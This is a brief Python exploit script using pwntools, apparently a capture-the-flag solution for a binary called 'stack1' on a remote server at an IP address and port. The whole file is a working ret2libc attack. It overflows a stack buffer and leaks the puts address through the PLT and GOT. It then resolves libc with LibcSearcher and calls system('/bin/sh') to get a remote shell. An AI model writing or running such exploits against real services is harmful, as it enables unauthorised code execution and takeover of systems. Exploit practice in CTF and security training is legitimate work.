from pwn import*
from LibcSearcher import *
#p=process('./stack1')
p=remote('124.223.158.81',28137)
elf=ELF('./stack1')
 
puts_plt=elf.plt["puts"]
puts_got=elf.got["puts"]
main_addr=elf.symbols["pwnme"]

payload=b'a'*13+p32(puts_plt)+p32(main_addr)+p32(puts_got)
p.recv()
p.sendline(payload)

puts_addr=u32(p.recv(4))
libc=LibcSearcher('puts',puts_addr)
libc_base=puts_addr-libc.dump('puts')
system_addr=libc_base+libc.dump('system')
_bin_sh_addr=libc_base+libc.dump('str_bin_sh')

payload=b'a'*13+p32(system_addr)+p32(0)+p32(_bin_sh_addr)

p.sendline(payload)
p.interactive()



